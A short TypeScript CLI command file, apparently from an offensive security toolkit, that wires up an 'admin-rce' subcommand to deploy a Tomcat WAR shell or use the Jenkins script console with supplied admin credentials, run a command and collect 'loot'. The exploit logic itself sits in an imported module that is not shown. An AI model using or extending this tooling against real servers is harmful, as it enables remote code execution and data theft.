import { command } from "../../cli/shared.js";

export default command({ usage: "admin-rce <baseUrl> <panel> <user> <pass> <outdir> [--command id]", desc: "post-login exploit (Tomcat WAR shell/Jenkins console/loot)", run: async (ctx) => {    const { positional, flags, out, num, resolveProxy } = ctx;
const [url, panel, user, pass, dir] = positional as [string, string, string, string, string, ...string[]];

const { exploitAdmin } = await import("../../domain/adminRce.js");
const r = await exploitAdmin({ baseUrl: url, panel: panel as never, user, pass, outputRoot: dir, proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), command: typeof flags.command === "string" ? flags.command : undefined, keep: flags.keep === true });
out({ panel: r.panel, authenticated: r.authenticated, actions: r.actions, loot: r.loot, artifacts: r.artifacts });
return r.authenticated ? 0 : 1;
} });
